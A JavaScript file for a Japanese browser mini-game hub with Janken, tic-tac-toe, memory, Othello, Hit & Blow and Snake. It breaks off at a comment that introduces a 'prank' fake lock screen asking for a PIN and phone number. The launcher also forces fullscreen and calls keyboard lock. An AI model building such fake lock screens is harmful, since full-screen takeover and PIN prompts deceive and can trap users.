/* =========================================================
   Teruo Games — browser mini-game hub
   Light-minimal rebuild. Game algorithms preserved,
   presentation + shell rewritten.
   ========================================================= */

// ---------- tiny DOM helpers ----------
const q = (sel, root = document) => root.querySelector(sel);
const qa = (sel, root = document) => Array.from(root.querySelectorAll(sel));
const wait = (ms) => new Promise((r) => setTimeout(r, ms));

function snack(message, ms = 2200) {
  const el = q("#snackbar");
  el.textContent = message;
  el.classList.add("is-up");
  clearTimeout(snack._t);
  snack._t = setTimeout(() => el.classList.remove("is-up"), ms);
}

// ---------- decorative background drift ----------
(function driftOrbs() {
  qa(".orb").forEach((orb, i) => {
    orb.style.animationDelay = `${i * -3}s`;
  });
})();

// ---------- view + fullscreen control ----------
const Views = {
  home: q("#homeView"),
  arcade: q("#arcadeView"),
};
const arcadeTitle = q("#arcadeTitle");
const arcadeStage = q("#arcadeStage");

const TITLES = {
  janken: "じゃんけん",
  tictactoe: "○×ゲーム",
  memory: "神経衰弱",
  othello: "オセロ",
  hitblow: "数字当て",
  snake: "スネーク",
  prank: "ロック解除",
};

let liveGame = null;
let liveCleanup = null;

async function goFullscreen() {
  navigator.keyboard?.lock?.();
  const el = document.documentElement;
  try {
    if (el.requestFullscreen) await el.requestFullscreen({ navigationUI: "hide" });
    else if (el.webkitRequestFullscreen) await el.webkitRequestFullscreen();
    else if (el.webkitEnterFullscreen) await el.webkitEnterFullscreen();
  } catch (e) {
    /* iOS Safari may refuse — fine */
  }
}

async function leaveFullscreen() {
  try {
    if (document.fullscreenElement && document.exitFullscreen)
      await document.exitFullscreen();
    else if (document.webkitFullscreenElement && document.webkitExitFullscreen)
      await document.webkitExitFullscreen();
  } catch (e) {}
}

function launchGame(key) {
  liveGame = key;
  arcadeTitle.textContent = TITLES[key] || "ゲーム";
  Views.home.classList.remove("is-shown");
  Views.arcade.classList.add("is-shown");
  arcadeStage.innerHTML = "";
  if (typeof liveCleanup === "function") {
    try {
      liveCleanup();
    } catch (e) {}
    liveCleanup = null;
  }

  const boot = REGISTRY[key];
  if (boot) liveCleanup = boot(arcadeStage) || null;

  goFullscreen();
  window.scrollTo(0, 0);
}

function quitGame() {
  if (typeof liveCleanup === "function") {
    try {
      liveCleanup();
    } catch (e) {}
    liveCleanup = null;
  }
  arcadeStage.innerHTML = "";
  Views.arcade.classList.remove("is-shown");
  Views.home.classList.add("is-shown");
  liveGame = null;
  leaveFullscreen();
}

qa("#playGrid .play-tile").forEach((tile) => {
  tile.addEventListener("click", () => launchGame(tile.dataset.game));
});
q("#exitGameBtn").addEventListener("click", quitGame);
q("#toggleFullBtn").addEventListener("click", () => {
  if (document.fullscreenElement || document.webkitFullscreenElement)
    leaveFullscreen();
  else goFullscreen();
});

// shared markup builders for in-game chrome
function scoreboard(cells) {
  return `<div class="hud">${cells
    .map(
      (c) =>
        `<div class="hud-cell${c.role ? " " + c.role : ""}"><span class="hud-label">${c.label}</span><span class="hud-value" id="${c.id}">${c.value ?? "0"}</span></div>`,
    )
    .join("")}</div>`;
}

// ===========================================================
//  GAME 1: じゃんけん (Janken)
// ===========================================================
function initJanken(stage) {
  const choices = ["rock", "paper", "scissors"];
  const emoji = { rock: "✊", paper: "🖐️", scissors: "✌️" };
  const label = { rock: "グー", paper: "パー", scissors: "チョキ" };
  let score = { you: 0, bot: 0, draw: 0 };

  stage.innerHTML = `
    ${scoreboard([
      { label: "あなた", id: "jkYou", role: "is-you" },
      { label: "引き分け", id: "jkDraw" },
      { label: "BOT", id: "jkBot", role: "is-bot" },
    ])}
    <div class="jk-arena">
      <div class="jk-hand" id="jkYouHand">❔</div>
      <div class="jk-vs">VS</div>
      <div class="jk-hand" id="jkBotHand">❔</div>
    </div>
    <div class="banner is-info" id="jkMsg">最初はグー！じゃんけん…</div>
    <div class="jk-picks">
      <button class="jk-pick" data-choice="rock" aria-label="グー">✊</button>
      <button class="jk-pick" data-choice="paper" aria-label="パー">🖐️</button>
      <button class="jk-pick" data-choice="scissors" aria-label="チョキ">✌️</button>
    </div>
    <div class="btn-row" style="margin-top:24px;">
      <button class="btn-soft" id="jkReset">リセット</button>
    </div>
  `;

  const youHand = q("#jkYouHand", stage);
  const botHand = q("#jkBotHand", stage);
  const msg = q("#jkMsg", stage);
  let busy = false;

  async function play(youChoice) {
    if (busy) return;
    busy = true;
    youHand.textContent = "❔";
    botHand.textContent = "❔";
    youHand.classList.add("is-shaking");
    botHand.classList.add("is-shaking");
    msg.textContent = "じゃんけん…";
    msg.className = "banner is-info";
    await wait(700);
    youHand.classList.remove("is-shaking");
    botHand.classList.remove("is-shaking");

    const botChoice = choices[Math.floor(Math.random() * 3)];
    youHand.textContent = emoji[youChoice];
    botHand.textContent = emoji[botChoice];

    let result;
    if (youChoice === botChoice) result = "draw";
    else if (
      (youChoice === "rock" && botChoice === "scissors") ||
      (youChoice === "paper" && botChoice === "rock") ||
      (youChoice === "scissors" && botChoice === "paper")
    )
      result = "win";
    else result = "lose";

    if (result === "win") {
      score.you++;
      msg.textContent = `🎉 あなたの勝ち！ (${label[youChoice]} vs ${label[botChoice]})`;
      msg.className = "banner is-win";
    } else if (result === "lose") {
      score.bot++;
      msg.textContent = `😵 あなたの負け… (${label[youChoice]} vs ${label[botChoice]})`;
      msg.className = "banner is-lose";
    } else {
      score.draw++;
      msg.textContent = `🤝 あいこでしょ！`;
      msg.className = "banner is-draw";
    }

    q("#jkYou", stage).textContent = score.you;
    q("#jkBot", stage).textContent = score.bot;
    q("#jkDraw", stage).textContent = score.draw;
    busy = false;
  }

  qa(".jk-pick", stage).forEach((b) =>
    b.addEventListener("click", () => play(b.dataset.choice)),
  );
  q("#jkReset", stage).addEventListener("click", () => {
    score = { you: 0, bot: 0, draw: 0 };
    q("#jkYou", stage).textContent = "0";
    q("#jkBot", stage).textContent = "0";
    q("#jkDraw", stage).textContent = "0";
    youHand.textContent = "❔";
    botHand.textContent = "❔";
    msg.textContent = "最初はグー！じゃんけん…";
    msg.className = "banner is-info";
  });
}

// ===========================================================
//  GAME 2: ○×ゲーム (Tic Tac Toe)
// ===========================================================
function initTicTacToe(stage) {
  stage.innerHTML = `
    ${scoreboard([
      { label: "あなた (○)", id: "tttYou", role: "is-you" },
      { label: "引き分け", id: "tttDraw" },
      { label: "BOT (×)", id: "tttBot", role: "is-bot" },
    ])}
    <div class="banner is-info" id="tttMsg">あなたのターン！マスを選んでね</div>
    <div class="ttt-grid" id="tttGrid"></div>
    <div class="btn-row" style="margin-top:18px;">
      <button class="btn-go" id="tttNew">もう一度</button>
    </div>
  `;
  const gridEl = q("#tttGrid", stage);
  const msg = q("#tttMsg", stage);
  let board,
    busy = false,
    score = { you: 0, bot: 0, draw: 0 };
  const HUMAN = "O",
    BOT = "X";
  const WIN_LINES = [
    [0, 1, 2],
    [3, 4, 5],
    [6, 7, 8],
    [0, 3, 6],
    [1, 4, 7],
    [2, 5, 8],
    [0, 4, 8],
    [2, 4, 6],
  ];

  function render(highlight = []) {
    gridEl.innerHTML = "";
    board.forEach((v, i) => {
      const cell = document.createElement("div");
      cell.className = "ttt-cell";
      if (v === "O") cell.classList.add("is-o");
      else if (v === "X") cell.classList.add("is-x");
      if (highlight.includes(i)) cell.classList.add("is-win");
      cell.textContent = v === "O" ? "○" : v === "X" ? "×" : "";
      cell.addEventListener("click", () => handleClick(i));
      gridEl.appendChild(cell);
    });
  }

  function winner(b) {
    for (const line of WIN_LINES) {
      const [a, bi, c] = line;
      if (b[a] && b[a] === b[bi] && b[a] === b[c]) return { mark: b[a], line };
    }
    if (b.every((x) => x)) return { mark: "draw" };
    return null;
  }

  function minimax(b, isBot) {
    const w = winner(b);
    if (w) {
      if (w.mark === BOT) return { score: 1 };
      if (w.mark === HUMAN) return { score: -1 };
      return { score: 0 };
    }
    let best = isBot ? { score: -Infinity } : { score: Infinity };
    for (let i = 0; i < 9; i++) {
      if (!b[i]) {
        b[i] = isBot ? BOT : HUMAN;
        const result = minimax(b, !isBot);
        b[i] = "";
        if (isBot ? result.score > best.score : result.score < best.score) {
          best = { score: result.score, move: i };
        }
      }
    }
    return best;
  }

  function botMove() {
    if (Math.random() < 0.15) {
      const empty = board.map((v, i) => (v ? -1 : i)).filter((i) => i !== -1);
      return empty[Math.floor(Math.random() * empty.length)];
    }
    return minimax(board.slice(), true).move;
  }

  async function handleClick(i) {
    if (busy || board[i]) return;
    board[i] = HUMAN;
    render();
    let w = winner(board);
    if (w) return endRound(w);
    busy = true;
    msg.textContent = "BOTが考え中…";
    msg.className = "banner is-info";
    await wait(450);
    const m = botMove();
    if (m !== undefined) board[m] = BOT;
    render();
    w = winner(board);
    if (w) endRound(w);
    else {
      msg.textContent = "あなたのターン！";
      msg.className = "banner is-info";
    }
    busy = false;
  }

  function endRound(w) {
    if (w.mark === HUMAN) {
      score.you++;
      msg.textContent = "🎉 やったね！あなたの勝ち！";
      msg.className = "banner is-win";
      render(w.line);
    } else if (w.mark === BOT) {
      score.bot++;
      msg.textContent = "😵 BOTの勝ち…";
      msg.className = "banner is-lose";
      render(w.line);
    } else {
      score.draw++;
      msg.textContent = "🤝 引き分け！";
      msg.className = "banner is-draw";
    }
    q("#tttYou", stage).textContent = score.you;
    q("#tttBot", stage).textContent = score.bot;
    q("#tttDraw", stage).textContent = score.draw;
    busy = true;
  }

  function newGame() {
    board = Array(9).fill("");
    busy = false;
    msg.textContent = "あなたのターン！マスを選んでね";
    msg.className = "banner is-info";
    render();
  }

  q("#tttNew", stage).addEventListener("click", newGame);
  newGame();
}

// ===========================================================
//  GAME 3: 神経衰弱 (Memory)
// ===========================================================
function initMemory(stage) {
  const SYMBOLS = ["🌸", "⛩️", "🍙", "🗻", "🎌", "🐱", "🌊", "🍣"];
  let cards,
    score = { you: 0, bot: 0 },
    currentTurn = "you",
    flipped = [],
    lockBoard = false,
    seen = [];

  stage.innerHTML = `
    ${scoreboard([
      { label: "あなた", id: "mmYou", role: "is-you" },
      { label: "BOT", id: "mmBot", role: "is-bot" },
    ])}
    <div class="banner is-info" id="mmMsg">あなたのターン！カードを2枚めくってね</div>
    <div class="mm-grid" id="mmGrid"></div>
    <div class="btn-row" style="margin-top:18px;">
      <button class="btn-go" id="mmNew">新しいゲーム</button>
    </div>
  `;

  const gridEl = q("#mmGrid", stage);
  const msg = q("#mmMsg", stage);

  function shuffle(arr) {
    for (let i = arr.length - 1; i > 0; i--) {
      const j = Math.floor(Math.random() * (i + 1));
      [arr[i], arr[j]] = [arr[j], arr[i]];
    }
    return arr;
  }

  function render() {
    gridEl.innerHTML = "";
    cards.forEach((c, i) => {
      const card = document.createElement("div");
      card.className = "mm-card";
      if (c.flipped) card.classList.add("is-flipped");
      if (c.matched) card.classList.add("is-matched");
      card.innerHTML = `
        <div class="mm-inner">
          <div class="mm-face mm-front"></div>
          <div class="mm-face mm-back">${c.symbol}</div>
        </div>
      `;
      card.addEventListener("click", () => onCardClick(i));
      gridEl.appendChild(card);
    });
  }

  function updateScore() {
    q("#mmYou", stage).textContent = score.you;
    q("#mmBot", stage).textContent = score.bot;
  }

  async function onCardClick(i) {
    if (lockBoard || currentTurn !== "you") return;
    const c = cards[i];
    if (c.flipped || c.matched) return;
    c.flipped = true;
    seen.push(i);
    render();
    flipped.push(i);
    if (flipped.length === 2) {
      lockBoard = true;
      await wait(800);
      evaluate();
    }
  }

  function evaluate() {
    const [a, b] = flipped;
    if (cards[a].symbol === cards[b].symbol) {
      cards[a].matched = true;
      cards[b].matched = true;
      if (currentTurn === "you") score.you++;
      else score.bot++;
      updateScore();
      flipped = [];
      render();
      if (cards.every((c) => c.matched)) return endGame();
      lockBoard = false;
      if (currentTurn === "bot") setTimeout(botTurn, 800);
    } else {
      cards[a].flipped = false;
      cards[b].flipped = false;
      flipped = [];
      currentTurn = currentTurn === "you" ? "bot" : "you";
      render();
      if (currentTurn === "bot") {
        msg.textContent = "BOTのターン…";
        msg.className = "banner is-info";
        setTimeout(botTurn, 700);
      } else {
        msg.textContent = "あなたのターン！";
        msg.className = "banner is-info";
        lockBoard = false;
      }
    }
  }

  async function botTurn() {
    lockBoard = true;
    const symbolToIndices = new Map();
    seen.forEach((i) => {
      if (!cards[i].matched) {
        if (!symbolToIndices.has(cards[i].symbol))
          symbolToIndices.set(cards[i].symbol, []);
        symbolToIndices.get(cards[i].symbol).push(i);
      }
    });
    let pick1 = -1,
      pick2 = -1;
    for (const [, idxs] of symbolToIndices) {
      const unique = [...new Set(idxs)];
      if (unique.length >= 2) {
        pick1 = unique[0];
        pick2 = unique[1];
        break;
      }
    }

    const unseen = cards
      .map((c, i) => (!c.matched && !c.flipped ? i : -1))
      .filter((i) => i !== -1);
    const intel = () => Math.random() < 0.6; // ~60% recall

    if (pick1 === -1) {
      pick1 = unseen[Math.floor(Math.random() * unseen.length)];
    }
    cards[pick1].flipped = true;
    seen.push(pick1);
    render();
    await wait(700);

    if (pick2 === -1 || !intel()) {
      const knownMatch = seen.find(
        (i) =>
          i !== pick1 &&
          !cards[i].matched &&
          cards[i].symbol === cards[pick1].symbol &&
          !cards[i].flipped,
      );
      if (knownMatch !== undefined && intel()) {
        pick2 = knownMatch;
      } else {
        const avail = cards
          .map((c, i) => (!c.matched && !c.flipped ? i : -1))
          .filter((i) => i !== -1);
        pick2 = avail[Math.floor(Math.random() * avail.length)];
      }
    }
    if (pick2 !== undefined && pick2 !== -1) {
      cards[pick2].flipped = true;
      seen.push(pick2);
    }
    render();
    flipped = [pick1, pick2];
    await wait(900);
    evaluate();
  }

  function endGame() {
    if (score.you > score.bot) {
      msg.textContent = `🎉 ${score.you}対${score.bot} あなたの勝ち！`;
      msg.className = "banner is-win";
    } else if (score.you < score.bot) {
      msg.textContent = `😵 ${score.you}対${score.bot} BOTの勝ち`;
      msg.className = "banner is-lose";
    } else {
      msg.textContent = `🤝 ${score.you}対${score.bot} 引き分け！`;
      msg.className = "banner is-draw";
    }
  }

  function newGame() {
    cards = shuffle([...SYMBOLS, ...SYMBOLS]).map((s) => ({
      symbol: s,
      flipped: false,
      matched: false,
    }));
    score = { you: 0, bot: 0 };
    currentTurn = "you";
    flipped = [];
    lockBoard = false;
    seen = [];
    updateScore();
    msg.textContent = "あなたのターン！カードを2枚めくってね";
    msg.className = "banner is-info";
    render();
  }

  q("#mmNew", stage).addEventListener("click", newGame);
  newGame();
}

// ===========================================================
//  GAME 4: オセロ (Othello / Reversi)
// ===========================================================
function initOthello(stage) {
  const SIZE = 8;
  const HUMAN = 1,
    BOT = 2;
  let board,
    turn,
    busy = false;
  const DIRS = [
    [-1, -1],
    [-1, 0],
    [-1, 1],
    [0, -1],
    [0, 1],
    [1, -1],
    [1, 0],
    [1, 1],
  ];

  stage.innerHTML = `
    ${scoreboard([
      { label: "あなた ⚫", id: "ovYou", value: "2", role: "is-you" },
      { label: "BOT ⚪", id: "ovBot", value: "2", role: "is-bot" },
    ])}
    <div class="banner is-info" id="ovMsg">あなたのターン！(緑の点に置けます)</div>
    <div class="ov-board" id="ovBoard"></div>
    <div class="btn-row" style="margin-top:18px;">
      <button class="btn-go" id="ovNew">新しいゲーム</button>
    </div>
  `;
  const boardEl = q("#ovBoard", stage);
  const msg = q("#ovMsg", stage);

  function inBounds(r, c) {
    return r >= 0 && r < SIZE && c >= 0 && c < SIZE;
  }
  function opp(p) {
    return p === HUMAN ? BOT : HUMAN;
  }

  function flips(b, r, c, player) {
    if (b[r][c] !== 0) return [];
    const captured = [];
    for (const [dr, dc] of DIRS) {
      let rr = r + dr,
        cc = c + dc,
        line = [];
      while (inBounds(rr, cc) && b[rr][cc] === opp(player)) {
        line.push([rr, cc]);
        rr += dr;
        cc += dc;
      }
      if (line.length && inBounds(rr, cc) && b[rr][cc] === player)
        captured.push(...line);
    }
    return captured;
  }

  function legalMoves(b, player) {
    const moves = [];
    for (let r = 0; r < SIZE; r++)
      for (let c = 0; c < SIZE; c++) {
        const f = flips(b, r, c, player);
        if (f.length) moves.push({ r, c, flips: f });
      }
    return moves;
  }

  function applyMove(b, move, player) {
    b[move.r][move.c] = player;
    move.flips.forEach(([r, c]) => (b[r][c] = player));
  }

  function count(b) {
    let h = 0,
      bot = 0;
    for (let r = 0; r < SIZE; r++)
      for (let c = 0; c < SIZE; c++) {
        if (b[r][c] === HUMAN) h++;
        else if (b[r][c] === BOT) bot++;
      }
    return { h, bot };
  }

  function render() {
    const legal = turn === HUMAN && !busy ? legalMoves(board, HUMAN) : [];
    const legalSet = new Set(legal.map((m) => m.r * SIZE + m.c));
    boardEl.innerHTML = "";
    for (let r = 0; r < SIZE; r++) {
      for (let c = 0; c < SIZE; c++) {
        const cell = document.createElement("div");
        cell.className = "ov-cell";
        if (legalSet.has(r * SIZE + c)) cell.classList.add("is-legal");
        if (board[r][c] === HUMAN)
          cell.innerHTML = '<div class="ov-disc is-black"></div>';
        else if (board[r][c] === BOT)
          cell.innerHTML = '<div class="ov-disc is-white"></div>';
        cell.addEventListener("click", () => onCellClick(r, c));
        boardEl.appendChild(cell);
      }
    }
    const ct = count(board);
    q("#ovYou", stage).textContent = ct.h;
    q("#ovBot", stage).textContent = ct.bot;
  }

  async function onCellClick(r, c) {
    if (busy || turn !== HUMAN) return;
    const f = flips(board, r, c, HUMAN);
    if (!f.length) return;
    applyMove(board, { r, c, flips: f }, HUMAN);
    turn = BOT;
    render();
    await wait(250);
    await proceed();
  }

  const POS_WEIGHT = [
    [100, -10, 8, 6, 6, 8, -10, 100],
    [-10, -25, -4, -4, -4, -4, -25, -10],
    [8, -4, 6, 4, 4, 6, -4, 8],
    [6, -4, 4, 0, 0, 4, -4, 6],
    [6, -4, 4, 0, 0, 4, -4, 6],
    [8, -4, 6, 4, 4, 6, -4, 8],
    [-10, -25, -4, -4, -4, -4, -25, -10],
    [100, -10, 8, 6, 6, 8, -10, 100],
  ];

  function botPick() {
    const moves = legalMoves(board, BOT);
    if (!moves.length) return null;
    let best = moves[0],
      bestScore = -Infinity;
    for (const m of moves) {
      const score = POS_WEIGHT[m.r][m.c] + m.flips.length * 1.5;
      if (score > bestScore) {
        bestScore = score;
        best = m;
      }
    }
    return best;
  }

  async function proceed() {
    busy = true;
    while (turn === BOT) {
      const move = botPick();
      if (!move) {
        turn = HUMAN;
        if (!legalMoves(board, HUMAN).length) return endGame();
        msg.textContent = "BOTはパス！あなたのターン";
        msg.className = "banner is-info";
        break;
      }
      msg.textContent = "BOTが考え中…";
      msg.className = "banner is-info";
      await wait(500);
      applyMove(board, move, BOT);
      turn = HUMAN;
      render();
    }
    if (turn === HUMAN) {
      const human = legalMoves(board, HUMAN);
      if (!human.length) {
        const bot = legalMoves(board, BOT);
        if (!bot.length) return endGame();
        snack("置けないのでパス！", 1600);
        turn = BOT;
        busy = false;
        await proceed();
        return;
      }
      msg.textContent = "あなたのターン！(緑の点に置けます)";
      msg.className = "banner is-info";
    }
    busy = false;
    render();
  }

  function endGame() {
    const c = count(board);
    if (c.h > c.bot) {
      msg.textContent = `🎉 ${c.h}対${c.bot} あなたの勝利！`;
      msg.className = "banner is-win";
    } else if (c.h < c.bot) {
      msg.textContent = `😵 ${c.h}対${c.bot} BOTの勝利`;
      msg.className = "banner is-lose";
    } else {
      msg.textContent = `🤝 ${c.h}対${c.bot} 引き分け`;
      msg.className = "banner is-draw";
    }
    busy = true;
    render();
  }

  function newGame() {
    board = Array.from({ length: SIZE }, () => Array(SIZE).fill(0));
    const m = SIZE / 2;
    board[m - 1][m - 1] = BOT;
    board[m][m] = BOT;
    board[m - 1][m] = HUMAN;
    board[m][m - 1] = HUMAN;
    turn = HUMAN;
    busy = false;
    msg.textContent = "あなたのターン！(緑の点に置けます)";
    msg.className = "banner is-info";
    render();
  }

  q("#ovNew", stage).addEventListener("click", newGame);
  newGame();
}

// ===========================================================
//  GAME 5: 数字当て (Hit & Blow)
// ===========================================================
function initHitBlow(stage) {
  let secret, attempts;

  stage.innerHTML = `
    ${scoreboard([
      { label: "回数", id: "hbCount" },
      {
        label: "最高記録",
        id: "hbBest",
        value: localStorage.getItem("hb-best") || "-",
      },
    ])}
    <div class="banner is-info" id="hbMsg">4桁の数字を当ててね！(数字は全て異なる)</div>
    <div class="hb-inputs">
      <input type="tel" maxlength="1" inputmode="numeric" pattern="[0-9]" id="hb0">
      <input type="tel" maxlength="1" inputmode="numeric" pattern="[0-9]" id="hb1">
      <input type="tel" maxlength="1" inputmode="numeric" pattern="[0-9]" id="hb2">
      <input type="tel" maxlength="1" inputmode="numeric" pattern="[0-9]" id="hb3">
    </div>
    <p class="hb-rules">
      <strong class="is-hit">HIT</strong>=位置も数字も合っている<br>
      <strong class="is-blow">BLOW</strong>=数字は合っているが位置が違う<br>
      4 HIT で勝利！
    </p>
    <div class="btn-row">
      <button class="btn-go" id="hbGuess">予想する</button>
      <button class="btn-soft" id="hbReset">リセット</button>
    </div>
    <div class="hb-log" id="hbLog"></div>
  `;

  const inputs = [0, 1, 2, 3].map((i) => q("#hb" + i, stage));
  const msg = q("#hbMsg", stage);
  const log = q("#hbLog", stage);

  inputs.forEach((inp, i) => {
    inp.addEventListener("input", (e) => {
      e.target.value = e.target.value.replace(/[^0-9]/g, "");
      if (e.target.value && i < 3) inputs[i + 1].focus();
    });
    inp.addEventListener("keydown", (e) => {
      if (e.key === "Backspace" && !inp.value && i > 0) inputs[i - 1].focus();
      if (e.key === "Enter") guess();
    });
  });

  function genSecret() {
    const digits = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9];
    for (let i = digits.length - 1; i > 0; i--) {
      const j = Math.floor(Math.random() * (i + 1));
      [digits[i], digits[j]] = [digits[j], digits[i]];
    }
    return digits.slice(0, 4);
  }

  function guess() {
    const vals = inputs.map((i) => i.value);
    if (vals.some((v) => v === "")) {
      msg.textContent = "4桁すべて入力してね！";
      msg.className = "banner is-lose";
      return;
    }
    const nums = vals.map(Number);
    if (new Set(nums).size !== 4) {
      msg.textContent = "数字は全て異なる必要があります！";
      msg.className = "banner is-lose";
      return;
    }
    attempts++;
    let hit = 0,
      blow = 0;
    nums.forEach((n, i) => {
      if (n === secret[i]) hit++;
      else if (secret.includes(n)) blow++;
    });

    const row = document.createElement("div");
    row.className = "hb-row";
    row.innerHTML = `
      <div class="hb-guess">${vals.join(" ")}</div>
      <div class="hb-hit">🎯 ${hit} HIT</div>
      <div class="hb-blow">💨 ${blow} BLOW</div>
    `;
    log.insertBefore(row, log.firstChild);

    q("#hbCount", stage).textContent = attempts;

    if (hit === 4) {
      msg.textContent = `🎉 正解！${attempts}回で当てたよ！`;
      msg.className = "banner is-win";
      const prev = parseInt(localStorage.getItem("hb-best") || "999");
      if (attempts < prev) {
        localStorage.setItem("hb-best", attempts);
        q("#hbBest", stage).textContent = attempts;
        snack("🏆 新記録！");
      }
      inputs.forEach((i) => (i.disabled = true));
      q("#hbGuess", stage).disabled = true;
    } else {
      msg.textContent = `${hit} HIT, ${blow} BLOW！次の予想は？`;
      msg.className = "banner is-info";
      inputs.forEach((i) => (i.value = ""));
      inputs[0].focus();
    }
  }

  function reset() {
    secret = genSecret();
    attempts = 0;
    q("#hbCount", stage).textContent = "0";
    log.innerHTML = "";
    msg.textContent = "4桁の数字を当ててね！(数字は全て異なる)";
    msg.className = "banner is-info";
    inputs.forEach((i) => {
      i.value = "";
      i.disabled = false;
    });
    q("#hbGuess", stage).disabled = false;
    inputs[0].focus();
  }

  q("#hbGuess", stage).addEventListener("click", guess);
  q("#hbReset", stage).addEventListener("click", reset);
  reset();
}

// ===========================================================
//  GAME 6: スネーク (Snake)
// ===========================================================
function initSnake(stage) {
  stage.innerHTML = `
    ${scoreboard([
      { label: "スコア", id: "snScore" },
      {
        label: "ハイスコア",
        id: "snBest",
        value: localStorage.getItem("snake-best") || "0",
      },
    ])}
    <div class="banner is-info" id="snMsg">矢印キー / スワイプ / 下のボタンで操作！</div>
    <div class="sn-wrap">
      <canvas id="snCanvas" width="420" height="420"></canvas>
      <div class="sn-pad">
        <button class="sn-up" aria-label="上">▲</button>
        <button class="sn-left" aria-label="左">◀</button>
        <button class="sn-right" aria-label="右">▶</button>
        <button class="sn-down" aria-label="下">▼</button>
      </div>
      <div class="btn-row" style="margin-top:18px;">
        <button class="btn-go" id="snNew">もう一度</button>
      </div>
    </div>
  `;

  const canvas = q("#snCanvas", stage);
  const ctx = canvas.getContext("2d");
  const GRID = 20,
    CELL = canvas.width / GRID;
  let snake, dir, queuedDir, food, score, dead, raf, lastTick;

  function reset() {
    snake = [
      { x: 10, y: 10 },
      { x: 9, y: 10 },
      { x: 8, y: 10 },
    ];
    dir = { x: 1, y: 0 };
    queuedDir = { x: 1, y: 0 };
    food = randomFood();
    score = 0;
    dead = false;
    lastTick = 0;
    q("#snScore", stage).textContent = "0";
    q("#snMsg", stage).textContent = "矢印キー / スワイプ / 下のボタンで操作！";
    q("#snMsg", stage).className = "banner is-info";
    if (raf) cancelAnimationFrame(raf);
    loop(performance.now());
  }

  function randomFood() {
    while (true) {
      const f = {
        x: Math.floor(Math.random() * GRID),
        y: Math.floor(Math.random() * GRID),
      };
      if (!snake.some((s) => s.x === f.x && s.y === f.y)) return f;
    }
  }

  function step() {
    if (queuedDir.x !== -dir.x || queuedDir.y !== -dir.y) dir = queuedDir;
    const head = { x: snake[0].x + dir.x, y: snake[0].y + dir.y };
    if (head.x < 0 || head.x >= GRID || head.y < 0 || head.y >= GRID)
      return die();
    if (snake.some((s) => s.x === head.x && s.y === head.y)) return die();
    snake.unshift(head);
    if (head.x === food.x && head.y === food.y) {
      score++;
      q("#snScore", stage).textContent = score;
      food = randomFood();
    } else snake.pop();
  }

  function draw() {
    ctx.fillStyle = "#f1ede5";
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    // soft grid
    ctx.strokeStyle = "rgba(0,0,0,0.04)";
    ctx.lineWidth = 1;
    for (let i = 1; i < GRID; i++) {
      ctx.beginPath();
      ctx.moveTo(i * CELL, 0);
      ctx.lineTo(i * CELL, canvas.height);
      ctx.stroke();
      ctx.beginPath();
      ctx.moveTo(0, i * CELL);
      ctx.lineTo(canvas.width, i * CELL);
      ctx.stroke();
    }
    // food
    ctx.font = `${CELL * 0.9}px sans-serif`;
    ctx.textAlign = "center";
    ctx.textBaseline = "middle";
    ctx.fillText("🍎", food.x * CELL + CELL / 2, food.y * CELL + CELL / 2);
    // snake
    snake.forEach((s, i) => {
      ctx.fillStyle = i === 0 ? "#2f9e6e" : "#62c98a";
      const pad = 1.5;
      const r = CELL * 0.28;
      const x = s.x * CELL + pad,
        y = s.y * CELL + pad,
        w = CELL - pad * 2,
        h = CELL - pad * 2;
      ctx.beginPath();
      ctx.moveTo(x + r, y);
      ctx.lineTo(x + w - r, y);
      ctx.quadraticCurveTo(x + w, y, x + w, y + r);
      ctx.lineTo(x + w, y + h - r);
      ctx.quadraticCurveTo(x + w, y + h, x + w - r, y + h);
      ctx.lineTo(x + r, y + h);
      ctx.quadraticCurveTo(x, y + h, x, y + h - r);
      ctx.lineTo(x, y + r);
      ctx.quadraticCurveTo(x, y, x + r, y);
      ctx.fill();
      if (i === 0) {
        ctx.fillStyle = "#fff";
        const eyeOff = CELL * 0.18;
        ctx.beginPath();
        ctx.arc(x + w / 2 - eyeOff, y + h / 2 - eyeOff, CELL * 0.08, 0, Math.PI * 2);
        ctx.arc(x + w / 2 + eyeOff, y + h / 2 - eyeOff, CELL * 0.08, 0, Math.PI * 2);
        ctx.fill();
      }
    });
  }

  function die() {
    dead = true;
    q("#snMsg", stage).textContent = `💀 ゲームオーバー！スコア: ${score}`;
    q("#snMsg", stage).className = "banner is-lose";
    const best = parseInt(localStorage.getItem("snake-best") || "0");
    if (score > best) {
      localStorage.setItem("snake-best", score);
      q("#snBest", stage).textContent = score;
      snack("🏆 新記録！");
    }
  }

  function loop(ts) {
    if (dead) return;
    const speed = Math.max(70, 180 - score * 4);
    if (ts - lastTick > speed) {
      step();
      lastTick = ts;
    }
    draw();
    raf = requestAnimationFrame(loop);
  }

  function setDir(dx, dy) {
    if (dx === -dir.x && dy === -dir.y) return;
    queuedDir = { x: dx, y: dy };
  }

  function onKey(e) {
    if (liveGame !== "snake") return;
    const key = e.key;
    if (key === "ArrowUp" || key === "w") {
      setDir(0, -1);
      e.preventDefault();
    } else if (key === "ArrowDown" || key === "s") {
      setDir(0, 1);
      e.preventDefault();
    } else if (key === "ArrowLeft" || key === "a") {
      setDir(-1, 0);
      e.preventDefault();
    } else if (key === "ArrowRight" || key === "d") {
      setDir(1, 0);
      e.preventDefault();
    }
  }
  window.addEventListener("keydown", onKey);

  let touchStart = null;
  canvas.addEventListener(
    "touchstart",
    (e) => {
      touchStart = { x: e.touches[0].clientX, y: e.touches[0].clientY };
    },
    { passive: true },
  );
  canvas.addEventListener(
    "touchend",
    (e) => {
      if (!touchStart) return;
      const t = e.changedTouches[0];
      const dx = t.clientX - touchStart.x;
      const dy = t.clientY - touchStart.y;
      if (Math.abs(dx) < 18 && Math.abs(dy) < 18) return;
      if (Math.abs(dx) > Math.abs(dy)) setDir(dx > 0 ? 1 : -1, 0);
      else setDir(0, dy > 0 ? 1 : -1);
      touchStart = null;
    },
    { passive: true },
  );

  q(".sn-up", stage).addEventListener("click", () => setDir(0, -1));
  q(".sn-down", stage).addEventListener("click", () => setDir(0, 1));
  q(".sn-left", stage).addEventListener("click", () => setDir(-1, 0));
  q(".sn-right", stage).addEventListener("click", () => setDir(1, 0));
  q("#snNew", stage).addEventListener("click", reset);

  reset();

  return () => {
    if (raf) cancelAnimationFrame(raf);
    window.removeEventListener("keydown", onKey);
    dead = true;
  };
}

// ===========================================================
//  GAME 7: ロック解除 (Dokkiri Lock — prank)
//  ----------------------------------------------------------
//  IMPORTANT: this is a joke game. ALL user input (PIN, phone
//  number) stays in local variables and is NEVER stored,
